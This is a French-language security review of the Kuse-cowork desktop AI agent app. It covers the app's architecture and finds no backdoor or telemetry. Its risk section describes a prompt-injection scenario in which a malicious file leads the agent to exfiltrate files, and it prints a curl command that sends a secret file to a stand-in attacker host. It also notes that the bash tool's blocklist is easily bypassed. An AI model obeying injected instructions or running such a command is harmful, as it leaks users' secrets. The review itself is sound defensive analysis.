# Analyse de sécurité et d'architecture : Kuse-cowork

Ce document présente une analyse détaillée de l'architecture et de la sécurité du repository Kuse-cowork, en répondant spécifiquement aux questions concernant la présence de portes dérobées (backdoors) et de potentielles fuites de données vers l'extérieur.

## 1. Fonctionnement complet du système

Le projet "Kuse Cowork" est une application de bureau (desktop) open-source développée avec le framework **Tauri**.

L'architecture se divise en deux parties :
*   **Le Frontend (Interface Utilisateur) :** Développé en TypeScript avec **SolidJS** et stylisé classiquement. Il sert à l'affichage de l'interface (chat, paramètres, sélection des modèles) et transmet les requêtes de l'utilisateur au backend via le système de communication local de Tauri (appels `invoke`). Le frontend maintient la logique d'état et le rendu.
*   **Le Backend (Cœur de l'application) :** Écrit en **Rust**. C'est lui qui effectue le véritable travail.
    *   **Agent LLM :** Il intègre des clients HTTP (via la bibliothèque `reqwest`) qui formatent et envoient les instructions aux fournisseurs de modèles de langage (LLM) sélectionnés par l'utilisateur (Anthropic, OpenAI, Google, Ollama pour le local, etc.).
    *   **Exécution d'outils (Tool Executor) :** Pour agir sur le système local, l'agent dispose d'outils. Il peut lire/écrire/éditer des fichiers de manière native, exécuter des scripts shell via l'outil `bash`, et interagir avec **Docker** (via la bibliothèque `bollard`) pour exécuter du code de manière plus isolée (conteneurs).
    *   **Base de données :** Il utilise SQLite en local (avec la crate `rusqlite`) pour stocker l'historique des conversations, les tâches, les messages et la configuration (incluant les clés d'API).
    *   **Intégration MCP :** Il permet de connecter des serveurs externes via le protocole MCP (Model Context Protocol).

**Flux de données classique :**
L'utilisateur tape un message -> Le Frontend l'envoie au Backend Rust -> Le Backend récupère l'historique dans SQLite -> Le Backend forge une requête HTTP avec la clé API de l'utilisateur -> Il l'envoie au fournisseur (ex: Anthropic) -> Il reçoit la réponse (souvent en streaming) -> Si le modèle demande l'exécution d'un outil, le Backend l'exécute (ex: lire un fichier) et renvoie le résultat au LLM -> Le résultat final est renvoyé au Frontend.

## 2. Analyse de sécurité : Y a-t-il une porte dérobée ?

**Conclusion : Non, aucune trace de porte dérobée n'a été détectée.**

Les recherches ont porté sur plusieurs aspects :
1.  **Exfiltration de données (Tracking / Analytics) :** Le code ne contient aucun script de télémétrie, de pistage (Google Analytics, Sentry, Mixpanel, etc.) ni de "beacon".
2.  **Destinations réseau cachées :** L'analyse des appels réseau (`fetch` côté frontend, `reqwest` côté backend) montre que les seules requêtes sortantes sont explicitement dirigées vers les URL des fournisseurs de modèles configurés dans `src/stores/settings.ts` et `src-tauri/src/llm_client.rs` (ex: `https://api.anthropic.com`, `https://api.openai.com`, ou `localhost` pour Ollama). Aucune requête HTTP vers des serveurs tiers non documentés ou serveurs de l'auteur n'est effectuée.
3.  **Gestion des clés API :** Les clés API sont stockées localement dans la base SQLite (`kuse-cowork.db` dans le dossier de configuration de l'OS) et ne sont utilisées que comme en-têtes d'autorisation (Authorization Headers) vers les services de LLM officiels.
4.  **Dépendances (Supply chain attack) :** Le fichier `package.json` (frontend) et le fichier `Cargo.toml` (backend) ne listent que des dépendances standards, officielles et reconnues de l'écosystème (Tauri, SolidJS, Vite, Reqwest, Tokio, Serde). Aucun package obscur pouvant cacher une charge malveillante n'a été identifié.

## 3. Les données de l'utilisateur sont-elles envoyées à l'extérieur ?

**Uniquement vers le fournisseur d'Intelligence Artificielle (LLM) que vous avez configuré.**

Étant donné qu'il s'agit d'un "Agent" qui lit vos fichiers pour travailler, il est important de comprendre le comportement suivant :
*   Si vous configurez et utilisez un service cloud (comme l'API d'Anthropic / Claude, ou OpenAI), **le code source des fichiers ou le contenu des dossiers que vous lui demandez d'analyser seront envoyés sur les serveurs d'Anthropic ou d'OpenAI** pour que le modèle puisse les lire et vous répondre. C'est le fonctionnement normal de ce type d'application.
*   Si vous utilisez un modèle local (ex: via **Ollama** configuré sur `localhost`), **absolument aucune donnée ne quitte votre machine**.

## 4. Risques inhérents à l'architecture "Agent autonome"

Bien qu'il n'y ait pas de porte dérobée intentionnelle créée par l'auteur, l'application exécute un Agent IA qui a des permissions sur votre ordinateur.

*   L'outil `bash` permet au modèle d'exécuter des commandes système de manière autonome (il existe un filtre rudimentaire bloquant des commandes comme `rm -rf /` ou les fork bombs, mais il est aisément contournable si le modèle le souhaite ou s'il est manipulé, voir `src-tauri/src/tools/bash.rs`).
*   Si un utilisateur demande à l'Agent d'analyser un fichier malveillant (Prompt Injection), le modèle pourrait théoriquement être convaincu d'utiliser son accès `bash` pour exécuter du code malveillant sur votre machine, ou d'utiliser le réseau pour exfiltrer vos fichiers (`curl http://attaquant.com -d @mon_secret.txt`).
*   Une isolation partielle est proposée via Docker (outil `docker_run`), ce qui limite les risques pour certaines tâches si elles s'exécutent dans ce contexte.

**Recommandation de sécurité :** Exécutez cet outil dans un environnement confiné (Machine Virtuelle ou conteneur) si vous comptez lui faire lire des fichiers issus d'internet non vérifiés. Pour un usage sur des données internes de confiance, le risque est limité.
